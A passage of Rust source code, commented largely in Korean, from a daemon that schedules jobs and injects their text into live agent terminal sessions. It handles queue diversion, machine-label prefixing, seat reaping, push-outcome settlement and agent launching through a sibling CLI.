        let mut m = draft_diverts().lock().unwrap_or_else(|e| e.into_inner());
        let Some(rec) = m.get_mut(&(daemon.socket_path.clone(), surface.id, job.id.clone())) else {
            return;
        };
        let waited = rec.since.elapsed().as_secs();
        if rec.starved_noted || waited < threshold {
            return;
        }
        rec.starved_noted = true;
        waited
    };
    let (head, depth) = {
        let q = surface.pending_queue.lock().unwrap_or_else(|e| e.into_inner());
        match q.front().cloned() {
            Some(h) => (h, q.len()),
            None => return,
        }
    };
    let role = surface.role.lock().unwrap_or_else(|e| e.into_inner()).clone();
    // ★(0.14.43 · C5 · RQFIX) 좌석 진단 스냅샷 — 큐 락은 위 블록에서 이미 놓았다(파서·어댑터 읽기는 큐 락 밖). 이 사유(`schedule_divert(gate:draft …`)는
    //   `queue_remedy` 표의 **입력줄 계열**(`governance::blocked_is_input_line`)이라 계수·입력줄 가시성에 따라 3~9행(초안·기계 잔여·유령 계수 등)의 처방이 나간다 —
    //   진단 값은 실측이다. 그 밖의 `schedule_divert` 꼴(`gate:draft` 가 아닌 것)은 16행 `unknown`.
    let diag = crate::governance::queue_block_diag(daemon, surface);
    daemon.bus.publish(
        "queue.starved",
        "queue",
        Some(surface.id),
        crate::state::queue_starved_payload(
            &cys::surface_ref(surface.id),
            role,
            &head,
            waited,
            depth,
            &format!("schedule_divert(gate:draft · job {})", job.id),
            &diag,
        ),
    );
}

/// 스케줄 발화의 **좌석 큐 적재** 한 벌 — 큐 경유 잡과 모달 우회(U8 P1)가 같은 인자·같은 동결 규약을 쓴다.
fn enqueue_schedule_push(
    daemon: &Arc<Daemon>,
    job: &Job,
    sid: u64,
    text: &str,
    role_guard: Option<crate::alert_route::RoleGuard<'_>>,
    cap: usize,
    ttl_secs: Option<u64>,
) -> Result<(), String> {
    crate::alert_route::enqueue_into_seat(
        daemon,
        sid,
        text.to_string(),
        // ★(0.14.31 · 리뷰 R1 · claude minor) 발신 라벨은 **그 잡** 이다. 종전에는 데몬 경보의
        //   `"daemon"` 을 그대로 넘겨, 원장(`delivery::split_queue_from` → `from_label`)에
        //   스케줄 발화가 데몬 경보로 찍혔다 — 스케줄 축으로 집계하는 소비자에게는 이 잡의
        //   발화가 보이지 않았다. surface ref 형식이 아니므로 `from_label` 로 간다(§8 준수).
        Some(format!("{SCHEDULE_QUEUE_ORIGIN}:{}", job.id)),
        SCHEDULE_QUEUE_ORIGIN,
        cap,
        role_guard,
        // ★(성찰 A14) 스케줄 push 는 **kill-switch 만** 늦은 동결로 본다. 좌석 pause(헬스 조치
        //   `pause-queue`)는 배달을 미룰 뿐이고 항목은 큐에서 기다린다 — 그것을 실패로 접으면
        //   이 회차가 `schedule.fired` 에서 에러로 종결돼 다음 주기까지 일감이 오지 않는다.
        //   경보(`enqueue_alert`)는 반대다: 보류해도 잃지 않으므로 판정과 같은 술어를 쓴다.
        crate::alert_route::FreezeGuard::Daemon,
        ttl_secs,
    )
    .map(|_| ())
    .map_err(|e| format!("via_queue enqueue failed: {}", e.as_str()))
}

/// 선두 라벨(`[...]`) 유무 판정 — 판독자 `javis_mission._label_head` 와 **같은 규칙**이다:
/// 선행 공백과 투명문자(Cf: ZWSP/ZWNJ/ZWJ/BOM/word-joiner 등)를 벗긴 뒤 첫 글자가
/// `[`(U+005B) 또는 전각 `［`(U+FF3B) 이면 라벨이다. **길이 상한은 두지 않는다** —
/// 종전 80자 창은 그 자체가 공격 표적이었다(80자 넘는 라벨로 우회).
///
/// ★정직한 한계: 투명문자 집합은 python 쪽이 `unicodedata` 로 Cf **전체**를 보는 반면 여기는
///   실사용 목록만 열거한다. 두 판정은 **독립 층**이라(여기=부착 강제 / python=수신 판별)
///   불일치의 결과는 "이미 라벨인 문안에 라벨을 한 번 더 붙일 뻔한다" 정도이고, 그마저도
///   양쪽 목록에 없는 희귀 Cf 로 시작하는 문안에서만 일어난다 — 안전 방향의 차이다.
fn has_machine_label(text: &str) -> bool {
    for ch in text.chars() {
        if ch.is_whitespace() {
            continue;
        }
        // Cf(format)·zero-width 류: 눈에 안 보이는 선두 문자로 라벨 판정을 비껴가는 우회 차단.
        if matches!(ch, '\u{200b}'..='\u{200f}' | '\u{2060}'..='\u{2064}' | '\u{feff}' | '\u{00ad}' | '\u{061c}' | '\u{180e}' | '\u{2066}'..='\u{2069}' | '\u{202a}'..='\u{202e}')
        {
            continue;
        }
        return ch == '[' || ch == '\u{ff3b}';
    }
    false
}

/// ★(성찰 A4 · blocking) fresh 좌석의 **회수** — 미완료 항목이 있으면 닫지 않는다.
///
/// 종전 배선: `sleep(ttl)` → 처분을 최대 1,800초 기다림 → **무조건** `close_surface(Reap)`.
/// 그 마지막 한 줄이 조건 없는 폐기였다. `push_queued + fresh:true + close_after_secs:0`
/// (→ 하한 60초) 적재 후 승인 대기가 1,800초를 넘으면 활성 큐에 항목이 남아 있는데도 좌석이
/// 닫히고, 그 항목은 `record_active_drain(…, "surface_closed")` + `queue.dropped` 로 폐기된다 —
/// 잡의 일감은 끝내 실행되지 않는데 그 사실은 이미 `schedule.fired{detail:"queued"}`(성공)로
/// 보고된 뒤다. 게다가 [`surface_queue_pending`] 은 좌석이 사라지면 `false` 라
/// "처분이 정해졌다" 와 "좌석이 없어졌다" 가 **같은 모양**이었다.
///
/// 이제 시간 상한은 **회수 보류 + 안내 이벤트**다: 유예([`QUEUED_DELIVERY_GRACE_SECS`])를
/// 넘기면 `schedule.fresh_reap_deferred` 를 한 번 내고(그 뒤로는
/// [`QUEUED_DEFER_NOTICE_INTERVAL_SECS`] 간격으로 되풀이) **계속 기다린다**. 대기의 실질
/// 상한은 큐 항목 자신의 TTL 이 진다 — 배달이든 만료든 처분이 정해지면 즉시 회수된다.
/// 좌석이 이미 사라진 경우도 `close_surface` 가 멱등이라 그대로 지나간다.
/// 회수 타이머의 **네 시간축** — 프로덕션은 상수에서, 검체는 같은 비율의 압축 시계에서 만든다
/// (`tokio` 의 `test-util`(가상시간)은 이 크레이트의 feature 집합에 없다 — 축을 값으로 빼서
///  같은 배선을 그대로 돌린다). 세 번째와 네 번째가 종전에 **한 상수**로 묶여 있었다.
#[derive(Clone, Copy, Debug)]
struct ReapTiming {
    /// 좌석 회수까지의 기본 유예(잡의 `close_after_secs` · 큐 경유면 하한 60초).
    ttl: Duration,
    /// 처분 미정 상태에서 **안내를 내기 시작하는** 경계(회수 시각이 아니다).
    grace: Duration,
    /// 처분 확인 간격.
    poll: Duration,
    /// 유예를 넘긴 뒤 안내를 되풀이하는 간격.
    notice: Duration,
}

impl ReapTiming {
    fn for_job(ttl_secs: u64) -> Self {
        Self {
            ttl: Duration::from_secs(ttl_secs),
            grace: Duration::from_secs(QUEUED_DELIVERY_GRACE_SECS),
            poll: Duration::from_secs(QUEUED_CLOSE_POLL_SECS),
            notice: Duration::from_secs(QUEUED_DEFER_NOTICE_INTERVAL_SECS),
        }
    }

    /// 검체 전용 — **1000배 압축**(1초 → 1밀리초). 경계 건수·순서는 프로덕션과 동일하다.
    #[cfg(test)]
    fn compressed(ttl_secs: u64) -> Self {
        Self {
            ttl: Duration::from_millis(ttl_secs),
            grace: Duration::from_millis(QUEUED_DELIVERY_GRACE_SECS),
            poll: Duration::from_millis(QUEUED_CLOSE_POLL_SECS),
            notice: Duration::from_millis(QUEUED_DEFER_NOTICE_INTERVAL_SECS),
        }
    }
}

async fn reap_fresh_seat(
    d: Arc<Daemon>,
    sid: u64,
    job_id: String,
    t: ReapTiming,
    await_disposition: bool,
) {
    tokio::time::sleep(t.ttl).await;
    if await_disposition {
        let mut waited = Duration::ZERO;
        let mut since_notice = t.notice;
        // ★좌석 소멸과 처분 확정을 **가른다**: 좌석이 없어졌으면 더 기다릴 대상이 없다.
        //   ([`surface_queue_pending`] 하나만 보면 두 사실이 같은 `false` 로 접힌다.)
        while d.get_surface(sid).is_some() && surface_queue_pending(&d, sid) {
            if waited >= t.grace && since_notice >= t.notice {
                d.bus.publish(
                    "schedule.fresh_reap_deferred",
                    "schedule",
                    Some(sid),
                    json!({"job": job_id, "surface_id": sid,
                           "waited_secs": waited.as_secs(), "waited_ms": waited.as_millis() as u64,
                           "grace_secs": QUEUED_DELIVERY_GRACE_SECS,
                           "note": "적재된 일감의 처분이 아직 정해지지 않았다 — 좌석을 회수하지 않는다(회수하면 그 일감이 폐기된다)"}),
                );
                since_notice = Duration::ZERO;
            }
            tokio::time::sleep(t.poll).await;
            waited += t.poll;
            since_notice += t.poll;
        }
    }
    let _ = crate::governance::close_surface(&d, sid, crate::governance::CloseCause::Reap);
}

/// 그 좌석의 활성 큐에 아직 배달되지 않은 항목이 남아 있는가(처분 미정) — 좌석이 없으면 false.
fn surface_queue_pending(daemon: &Arc<Daemon>, sid: u64) -> bool {
    daemon
        .get_surface(sid)
        .is_some_and(|s| !s.pending_queue.lock().unwrap_or_else(|e| e.into_inner()).is_empty())
}

/// 라벨이 없으면 `[schedule <job-id>] ` 을 앞에 붙인다(실물 라벨 규약 `[wakeup <W-id>]` 와 동형).
fn ensure_machine_label(text: &str, job_id: &str) -> String {
    if has_machine_label(text) {
        return text.to_string();
    }
    format!("[schedule {job_id}] {text}")
}

/// 대상 좌석을 **한 임계영역**에서 확정한다 — 존재·생존·역할 결속을 함께 본다.
/// 락 순서: surfaces → roles(`close_surface`·`claim_role` 과 동순 · AB-BA 없음).
fn resolve_push_target(
    daemon: &Arc<Daemon>,
    sid: u64,
    role_guard: Option<crate::alert_route::RoleGuard<'_>>,
) -> Result<Arc<crate::state::Surface>, String> {
    let surfaces = daemon.surfaces.lock().unwrap();
    let surface = surfaces.get(&sid).cloned().ok_or("surface gone")?;
    if let Some(guard) = role_guard {
        let roles = daemon.roles.lock().unwrap();
        if !roles.iter().any(|(r, s)| *s == sid && guard.matches(r)) {
            return Err("role handed over between selection and inject".to_string());
        }
    }
    Ok(surface)
}

/// 살아있는 세션의 stdin에 과업을 주입 (bracketed paste + Return).
/// 전체 시퀀스가 writer 스레드의 단일 요청으로 직렬화돼
/// 동시 발화·동시 배달과 섞이지 않는다 (메시지 병합·오염 차단).
/// 확정된 좌석에 주입한다(조회를 다시 하지 않는다 — 확정과 주입 사이에 좌석이 바뀌지 않게).
///
/// ★(0.14.52 · S-a C6a) The push is ONE checked agent request (body + its own Return), and what used to happen at the hand-off
/// now waits for the writer's terminal ([`ScheduleSettle`], design 4.5):
/// - written with its Return: the input-line count is reset to "submitted (0)" - the 0.14.43 C8 rule (a ghost count left by a
///   lone Esc or an erased line kept blocking queue delivery with `input_pending`), now applied only when the line really was
///   submitted, and only while the input generation is still the one captured at the hand-off (a newer direct send or human
///   key is never erased);
/// - zero bytes: nothing is counted and the job's text is diverted once to the seat queue (its own receiver proof and hold),
///   so a refused heartbeat/wakeup is kept, not reported as pushed;
/// - stopped part-way: the accepted prefix is counted as machine input; nothing is retyped or erased (C7 owns the resume).
/// The knob `CYS_SCHEDULE_PUSH_COUNTS_SUBMIT=0` still turns the count reset off. **게이트(보류·전환 판정)는 이 함수 앞
/// `deliver_push_with` 의 H0 이고 무변경이다.**
///
/// 【임계영역】 The hand-off (`try_send`) and the capture of the input generation happen inside ONE `input_gate`: a direct send
/// that raises the count inside the gate lands either before the capture (it is then submitted with this push's Return and
/// counted as such, as before) or after it (the generation moved, so the settlement leaves it alone). No ledger I/O, journal
/// open or event inside the gate. The settlement takes the gate again on the writer thread; nobody who holds the gate waits
/// for a writer. `try_send` failure (channel full / writer gone) wrote nothing and changes nothing.
fn inject_on(
    daemon: &Arc<Daemon>,
    surface: &Arc<crate::state::Surface>,
    text: &str,
    origin: Option<PushOrigin>,
    d9: Option<crate::governance::D9WriterGuard>,
) -> Result<PushHandle, String> {
    let sid = surface.id;
    // ★(0.14.42 · 설계 C D3) 잡 문안은 사용자 입력이다 — 원장 선기록 앞에서 살균해 원장과 주입 본문을 맞춘다
    //   (writer 백스톱과 같은 값 · 표지 없는 문안은 할당 0 · 바이트 동일).
    let text = cys::paste_fence::sanitize(text);
    // ★R1 배달 원장 — 주입보다 앞(delivery.rs 불변식 ①). 자기 예약 wake
    //   (`cys schedule add --text "[wakeup] 다음 액션 착수" --to master`)가 시간이 지나
    //   stdin 으로 돌아오는 경로가 바로 여기다.
    crate::delivery::record_audited(
        daemon,
        sid,
        &text,
        crate::delivery::Origin::Schedule,
        None,
    );
    let text = text.into_owned();
    let request = crate::agent_write::Request::new(
        crate::agent_write::new_request_id((daemon.started_at * 1000.0) as u64),
        sid,
        "schedule",
        crate::delivery::digest_text(&text),
    );
    let outcome = Arc::new(std::sync::Mutex::new(None));
    let plan = crate::agent_write::Plan::paste(&text).with_submit(500, 0);
    let mut settle = ScheduleSettle {
        daemon: Arc::downgrade(daemon),
        surface: Arc::downgrade(surface),
        request_id: request.id.clone(),
        planned: plan.planned_bytes(),
        counts_submit: schedule_push_counts_submit(),
        gen_at_handoff: 0,
        text,
        origin,
        outcome: Arc::clone(&outcome),
    };
    let (proof, journal) = (surface.agent_proof(), daemon.agent_journal());
    // ★(0.14.43 · C8) 게이트는 원장 선기록 **뒤** · 인계 **앞**에서 잡는다(디스크 I/O 를 게이트 안에 넣지 않는다). 노브가 꺼졌으면 잡지 않는다.
    let gate = settle
        .counts_submit
        .then(|| surface.input_gate.lock().unwrap_or_else(|e| e.into_inner()));
    settle.gen_at_handoff = surface.input_gen.load(std::sync::atomic::Ordering::Acquire);
    let job = crate::agent_write::AgentJob {
        attempt: None,
        request: Arc::clone(&request),
        plan,
        proof,
        journal: Some(journal),
        resume: None,
        settle: Some(Box::new(move |t: &crate::agent_write::Terminal| settle.run(t))),
        guard: d9.as_ref().map(|g| g.guard()), // ★(0.14.56 · P1 D9 §5-7) in D9 scope the claim check; outside it none (the pin)
        note_body: true,  // the old Inject arm recorded every pushed body (owner None)
        body_owner: None,
    };
    let sent = surface.write_tx.try_send(crate::state::WriteReq::Agent(Box::new(job)));
    drop(gate);
    sent.map_err(|e| match e {
        std::sync::mpsc::TrySendError::Full(_) => "surface write channel full (pane stalled)".to_string(),
        std::sync::mpsc::TrySendError::Disconnected(_) => "surface writer closed".to_string(),
    })?;
    crate::agent_write::test_wait_settled(&request);
    Ok(PushHandle { request, outcome })
}

/// ★(0.14.52 · S-a C6a) What a refused push needs to keep its obligation: the job (its per-job queue divert, TTL and job result)
/// and the role guard the push was resolved under (re-checked by the queue at enqueue).
struct PushOrigin {
    job: Job,
    /// `(role, prefix)` of the [`crate::alert_route::RoleGuard`] used at resolution.
    role: Option<(String, bool)>,
}

/// The writer's verdict on one push, read by [`push_verdict`] for the job result.
#[derive(Debug, Clone, PartialEq, Eq)]
enum PushOutcome {
    /// Body and its Return written.
    Written,
    /// Zero bytes; the text is in the seat queue (diverted now, or already there from this job).
    Diverted,
    /// Zero bytes, and the text could not be kept in the queue.
    Refused(String),
    /// Stopped part-way (never retyped).
    Partial(String),
}

/// A handed-off push: its request (status reads) and the settlement's verdict.
struct PushHandle {
    request: Arc<crate::agent_write::Request>,
    outcome: Arc<std::sync::Mutex<Option<PushOutcome>>>,
}

/// ★(0.14.52 · S-a C6a) Settlement of one push after the writer's terminal (design 4.5). Runs on the seat's writer thread.
struct ScheduleSettle {
    daemon: std::sync::Weak<Daemon>,
    surface: std::sync::Weak<crate::state::Surface>,
    request_id: String,
    /// The exact bytes the plan writes (fence, body, Return) - the accepted prefix is a prefix of these.
    planned: Vec<u8>,
    /// `CYS_SCHEDULE_PUSH_COUNTS_SUBMIT` at the hand-off.
    counts_submit: bool,
    /// `input_gen` captured inside `input_gate` at the hand-off.
    gen_at_handoff: u64,
    text: String,
    origin: Option<PushOrigin>,
    outcome: Arc<std::sync::Mutex<Option<PushOutcome>>>,
}

impl ScheduleSettle {
    fn run(self, t: &crate::agent_write::Terminal) {
        use crate::agent_write::Terminal as T;
        let (Some(daemon), Some(s)) = (self.daemon.upgrade(), self.surface.upgrade()) else { return };
        let job_id = self.origin.as_ref().map_or("-", |o| o.job.id.as_str()).to_string();
        let outcome = match t {
            T::WrittenSubmitted { .. } => {
                if let Some(cleared) = self.reset_submitted_line(&s) {
                    note_push_cleared_pending(&daemon, &s, &job_id, cleared);
                }
                PushOutcome::Written
            }
            T::RefusedNoWrite { .. } | T::CancelledBeforeWrite => {
                let reason = match t {
                    T::RefusedNoWrite { reason } => reason.clone(),
                    _ => "cancelled".to_string(),
                };
                let kept = match &self.origin {
                    Some(o) => {
                        let guard = o.role.as_ref().map(|(r, prefix)| {
                            if *prefix {
                                crate::alert_route::RoleGuard::Prefix(r)
                            } else {
                                crate::alert_route::RoleGuard::Exact(r)
                            }
                        });
                        enqueue_schedule_divert(
                            &daemon,
                            &o.job,
                            s.id,
                            &self.text,
                            guard,
                            SCHEDULE_FALLBACK_HEADROOM,
                            schedule_divert_ttl_secs(&o.job),
                        )
                    }
                    None => Err("no job to divert".to_string()),
                };
                daemon.bus.publish(
                    "schedule.push_refused",
                    "schedule",
                    Some(s.id),
                    json!({"surface_ref": cys::surface_ref(s.id), "job": job_id, "request_id": self.request_id,
                           "reason": reason, "diverted": kept.is_ok(), "divert_error": kept.as_ref().err(),
                           "note": "Zero bytes were written for this push; nothing was counted. The text was diverted to the seat queue (delivered under the queue's own receiver proof) unless divert_error is set."}),
                );
                match kept {
                    Ok(_) => PushOutcome::Diverted,
                    Err(e) => PushOutcome::Refused(format!("{reason}; not queued: {e}")),
                }
            }
            T::WrittenBody { accepted } | T::PartialExact { accepted, .. } | T::PartialUnknown { accepted, .. } => {
                self.count_prefix(&s, accepted.total() as usize);
                let (reason, offset) = match t {
                    T::PartialExact { reason, envelope, .. } | T::PartialUnknown { reason, envelope, .. } => {
                        (reason.clone(), Some(envelope.body_offset))
                    }
                    _ => ("return_not_written".to_string(), None),
                };
                daemon.bus.publish(
                    "schedule.push_partial",
                    "schedule",
                    Some(s.id),
                    json!({"surface_ref": cys::surface_ref(s.id), "job": job_id, "request_id": self.request_id,
                           "kind": t.kind(), "reason": reason, "body_offset": offset,
                           "note": "The push stopped part-way; the daemon neither erases nor retypes the input line."}),
                );
                PushOutcome::Partial(format!("{} {reason}", t.kind()))
            }
        };
        *self.outcome.lock().unwrap_or_else(|e| e.into_inner()) = Some(outcome);
    }

    /// The written Return submitted the line: reset its count to 0 (the 0.14.43 C8 rule), only while the input generation is the
    /// hand-off's. Returns the cleared count when it was non-zero.
    fn reset_submitted_line(&self, surface: &crate::state::Surface) -> Option<PushClearedPending> {
        if !self.counts_submit {
            return None;
        }
        let _gate = surface.input_gate.lock().unwrap_or_else(|e| e.into_inner());
        if surface.input_gen.load(std::sync::atomic::Ordering::Acquire) != self.gen_at_handoff {
            return None; // a newer direct send / human key owns the line now: never erase it
        }
        // ★큐 인계 지점(`deliver_head_locked`)과 같은 계상 — 줄을 제출했으니 미제출 계수 0: `set_pending_input(0)` = 미러 0 · 세대 `input_gen` +1(owner 각인은 세대로 자동 무효).
        //   여기서는 0 이 아닌 줄을 0 으로 내리므로 사람 몫도 함께 0 으로 접는다 — 남기면 raw `human` 을 읽는 `draft_machine_owned`·`draft_divert_step` 이 잔여를 사람 초안으로 오인한다.
        let prev_bytes = surface.pending_input_bytes.load(std::sync::atomic::Ordering::Relaxed);
        let prev_human_bytes = {
            let mut st = surface.pending_input.lock().unwrap_or_else(|e| e.into_inner());
            let human = st.human.min(prev_bytes);
            st.human = 0;
            // ★(0.14.43 · R1F-IN ⓐ) 줄을 제출했다고 계상하면 잠정 Esc 면제 표식(`esc_exempt_pgid`)도 내린다(큐 인계 `take_esc_exempt` 와 같은 규약).
            st.esc_exempt_pgid = 0;
            #[cfg(unix)]
            surface.esc_exempt_pgid.store(0, std::sync::atomic::Ordering::Relaxed);
            human
        };
        surface.set_pending_input(0);
        (prev_bytes != 0).then_some(PushClearedPending { prev_bytes, prev_human_bytes })
    }

    /// A push that stopped part-way left its accepted prefix in the composer: count it as machine input (same generation rule).
    fn count_prefix(&self, surface: &crate::state::Surface, accepted: usize) {
        if accepted == 0 {
            return;
        }
        let _gate = surface.input_gate.lock().unwrap_or_else(|e| e.into_inner());
        if surface.input_gen.load(std::sync::atomic::Ordering::Acquire) == self.gen_at_handoff {
            surface.apply_pending_input(
                &self.planned[..accepted.min(self.planned.len())],
                crate::governance::InputOrigin::Machine,
            );
        }
    }
}

/// ★(0.14.52 · S-a C6a) Bounded wait for the writer's verdict on a push: design 4.5's 2,000 ms initial completion budget, then
/// `pushed(pending)` (never "pushed" by assumption). Only the job's own fire task waits; the tick does not.
const PUSH_SETTLE_BUDGET_MS: u64 = 2_000;

async fn push_verdict(how: &'static str, handed: Option<PushHandle>) -> Result<&'static str, String> {
    let Some(h) = handed else { return Ok(how) };
    let deadline = tokio::time::Instant::now() + Duration::from_millis(PUSH_SETTLE_BUDGET_MS);
    while !h.request.is_settled() && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let verdict = h.outcome.lock().unwrap_or_else(|e| e.into_inner()).clone();
    match verdict {
        Some(PushOutcome::Written) => Ok("pushed"),
        Some(PushOutcome::Diverted) => Ok("queued(refused)"),
        Some(PushOutcome::Refused(why)) => Err(format!("push refused (zero bytes): {why}")),
        Some(PushOutcome::Partial(why)) => Err(format!("push stopped part-way: {why}")),
        None => Ok("pushed(pending)"),
    }
}

/// ★(0.14.43 · C8) 직접 push 가 입력줄 미제출 계수를 **0 이 아닌 값에서** 0 으로 내렸다는 사실 — ★(0.14.52 · S-a C6a) the settlement ([`ScheduleSettle`]) produces it after the
/// written Return and [`note_push_cleared_pending`] turns it into the event.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct PushClearedPending {
    /// 계상 전 `pending_input_bytes`(전체 미제출 계수).
    prev_bytes: u64,
    /// 그중 사람 몫 — 불변식 `human ≤ count` 로 접은 값(진단 표면 `pending_input_human_bytes` 와 같은 읽기).
    prev_human_bytes: u64,
}

/// ★(0.14.43 · C8 · R1F-IN n-2) 순수 파서 — 노브 `CYS_SCHEDULE_PUSH_COUNTS_SUBMIT`(직접 push 인계 뒤 입력줄 계수를 0 으로 계상할지 · 기본 켬). **앞뒤 공백을 걷은 값이 `"0"` 일 때만 끈다**(= 종전 =
/// 계수·게이트 무접촉). 미설정·빈 값·그 밖의 값은 켬 — 이 노브는 안전 게이트가 아니라 계상의 롤백 손잡이다.
fn schedule_push_counts_submit_from_env(v: Option<&str>) -> bool {
    v.map(str::trim) != Some("0")
}

/// env 래퍼 — 호출마다 읽는다(프로세스 수명 1회 캐시가 아니다 · 같은 push 경로의 `CYS_MACHINE_INJECT_HOLD` 와 같은 `h_knob` 관례. 검체는 스레드 로컬 덮개로 값을 준다).
/// 발화(push)마다 1회라 틱 안 반복 읽기가 아니다.
fn schedule_push_counts_submit() -> bool {
    schedule_push_counts_submit_from_env(
        crate::governance::h_knob("CYS_SCHEDULE_PUSH_COUNTS_SUBMIT").as_deref(),
    )
}

/// ★(0.14.43 · C8) 직접 push 가 입력줄 계수를 0 으로 되돌렸다는 **관측용** 이벤트 1건 — 계수가 0 이 아닌 값에서 바뀐 경우에만 부른다(★(0.14.52 · S-a C6a) from the
/// settlement, after the push's Return was written).
/// 이름이 `alert.` 접두도 `alert_route::routable` 허용 목록도 아니어서 라우팅되지 않는다(경보가 아니다 · 검체로 핀 · `queue.input_pending_reset` 과 다른 이름).
fn note_push_cleared_pending(
    daemon: &Arc<Daemon>,
    surface: &Arc<crate::state::Surface>,
    job_id: &str,
    cleared: PushClearedPending,
) {
    daemon.bus.publish(
        "schedule.push_cleared_pending",
        "schedule",
        Some(surface.id),
        json!({"surface_ref": cys::surface_ref(surface.id),
               "prev_bytes": cleared.prev_bytes,
               "prev_human_bytes": cleared.prev_human_bytes,
               "job": job_id,
               "note": "직접 push 의 본문+Return 이 쓰인 뒤(writer 결판) 미제출 입력 계수를 0 으로 계상했다(유령 계수 해소 · 큐 배달과 같은 규약)"}),
    );
}

/// 부재 역할 자동 기동: 데몬이 형제 CLI의 launch-agent를 호출 (준비 폴링·지침 주입 재사용)
async fn launch_via_cli(daemon: &Arc<Daemon>, spec: &LaunchSpec) -> Result<u64, String> {
    use cys::SpawnPolicy;
    let cli = crate::state::sibling_cli_path();
    let mut cmd = tokio::process::Command::new(cli);
    cmd.arg("launch-agent")
        .arg("--role")
        .arg(&spec.role)
        .arg("--agent")
        .arg(&spec.agent)
        .env(
            cys::ENV_SOCKET,
            daemon.socket_path.to_string_lossy().as_ref(),
        )
        // ★U-7 결손 보강: 데몬이 낳는 **다른 CLI 자식은 전부** 이걸 걸고 있었는데
        // (main.rs 의 office-bridge·auto-restore·phoenix self-test) 여기만 빠져 있었다.
        // 없으면 이 자식 cys 가 소켓 연결에 실패했을 때 `spawn_detached_daemon` 으로
        // **라이벌 데몬을 낳는다** — 데몬 종료 중·소켓 교체 중에 정확히 그 창이 열린다.
        // 자기 데몬이 자기 경쟁자를 스폰하는 재귀 기동은 폭주(치명위험 ①) 경로다.
        .no_autostart()
        // ★U-7 등급 `Attached` — 아래에서 `.output()` 으로 **끝까지 기다리는** 유계 자식이다.
        // 분리하면 안 된다: 부모가 죽으면 함께 죽는 것이 정상 동작이고, 떼는 순간
        // 180초 상한이 걸린 이 호출이 남긴 자식이 고아로 잔존한다.
        // (flag 는 종전 `hide_console()` 과 동일한 CREATE_NO_WINDOW — 행동 무변경.)
        .spawn_policy(cys::ChildLifetime::Attached);
    if let Some(cwd) = &spec.cwd {
        cmd.arg("--cwd").arg(cwd);
    }
    // hang된 launch-agent가 fire 태스크를 영구 점유하지 않게 상한
    let out = tokio::time::timeout(Duration::from_secs(180), cmd.output())
        .await
        .map_err(|_| "launch-agent timed out (180s)".to_string())?
        .map_err(|e| format!("launch-agent spawn failed: {e}"))?;
    // ★(U-11) 종전엔 `success()` 1비트였다 — '깨졌다'와 '떴는데 사람이 관문을 통과시켜야
    //   한다'가 같은 값이었고, 그래서 진단 문안이 늘 "기동 실패"였다. 이제 세 갈래로 읽는다:
    //   성공 / **사람 필요**(surface 는 살아 있다) / 그 밖 실패.
    //   ★보류는 여전히 `Err` 다 — 그것이 이 함수의 계약에서 옳다. 호출부는 반환된 sid 에
    //   **곧바로 텍스트를 주입**하는데(`inject(daemon, sid, text)`), 관문 창에 주입하면 그
    //   붙여넣기의 Return 이 실측상 면책 창의 `No, exit` 을 눌러 노드를 종료시킨다.
    //   즉 여기서 Ok 를 내는 것은 '스케줄 job 한 건 성공' 이 아니라 '노드 1개 사망' 이다.
    if out.status.code() == Some(cys::EXIT_GATE_PENDING) {
        return Err(format!(
            "launch-agent gate-pending: pane 은 떴고 프로세스도 살아 있으나 첫기동 관문(테마·\
             로그인방식·OAuth·폴더신뢰·면책·새기능안내)에 갇혀 입력을 받지 못한다 — 좌석은 \
             닫지 않았다. 사람이 그 pane 에서 관문을 1회 통과시킨 뒤 재시도하라(`cys list` 로 \
             해당 pane 확인).\n{}",
            String::from_utf8_lossy(&out.stderr).trim()
        ));
    }
    if !out.status.success() {
        return Err(format!(
            "launch-agent failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        ));
    }
    // launch-agent는 마지막 줄에 surface ref를 출력한다
    let sid = String::from_utf8_lossy(&out.stdout)
        .lines()
        .rev()
        .find_map(|l| aiterm_parse(l.trim()))
        .ok_or("launch-agent did not print a surface ref")?;
    Ok(sid)
}

fn aiterm_parse(s: &str) -> Option<u64> {
    cys::parse_surface_ref(s)
}

/// ★0.14.1 수리 세대 마커 — 릴리스 게이트(scripts/verify_win_crt.py)가 출하 cysd 바이너리에서
/// 이 바이트열의 실재를 단언해 구베이스(0.14.3 이하) 빌드 출하를 차단한다.
/// **live RPC 가 참조하는 상수**라 어떤 플랫폼 링커도 제거할 수 없다 — `#[used]` static 은
/// MSVC link.exe 의 미참조 제거(/OPT:REF)에 소거됨을 CI run 30359522750 에서 실증(0/1),
/// 코드 경로 문자열 휴리스틱은 run 30357918475 에서 붕괴(부분열·컴파일러 재량). 3세대 메커니즘.
/// 부수 효용: `cys schedule list`(status RPC)에 fix_generation 으로 노출 — 현장 진단에서
/// 설치본의 수리 세대를 즉시 판별할 수 있다.
pub const FIX_GENERATION: &str = "cys-fix-w2-gen-0.14.4";

/// 후보 디렉토리에서 동봉 `bash.exe` 절대경로를 찾는다(순수 — 회귀 핀·OS 무관 컴파일).
/// 첫 실재 파일이 승자(후보 순서 = 우선순위). 없으면 None.
#[cfg(any(windows, test))]
fn resolve_bash_in(dirs: impl IntoIterator<Item = PathBuf>) -> Option<PathBuf> {
    dirs.into_iter()
        .map(|d| d.join("bash.exe"))
        .find(|c| c.is_file())
}

/// Windows 동봉 bash 후보 디렉토리(우선순위 순). runtime_bin_dirs(실재 디렉토리만)가 SOT이고,
/// PortableGit 의 `bash.exe` 정규 위치(`runtime/git/bin`)를 보수적으로 덧댄다 — runtime_bin_dirs 는
/// PATH 주입용이라 git/bin 을 싣지 않는데(그 자리엔 sh·bash 뿐), 셸 탐지는 그 디렉토리가 본진이다.
#[cfg(windows)]
fn windows_bash_candidates(exe_dir: &std::path::Path) -> Vec<std::path::PathBuf> {
    let mut dirs = cys::runtime_bin_dirs(exe_dir);
    dirs.push(exe_dir.join("runtime").join("git").join("bin"));
    dirs
}

/// 플랫폼별 셸 호출자 (program, flag).
/// Windows: **동봉 Git Bash 우선**(v0.13.22 백포트 · 2026-07-28). 데몬 built-in 잡 페이로드는 전부
///   POSIX 문법(`${VAR:-...}` 전개·`;` 연쇄·printf/tail 파이프)이라 cmd.exe 로는 파싱조차 되지 않아
///   윈도우 전원에서 주기 잡이 통째로 불능이었다. 동봉 PortableGit 의 bash.exe 를 찾으면
///   (절대경로, "-c")로 승격하고, 미탐지(비동봉 설치)일 때만 종전 cmd 폴백을 유지한다.
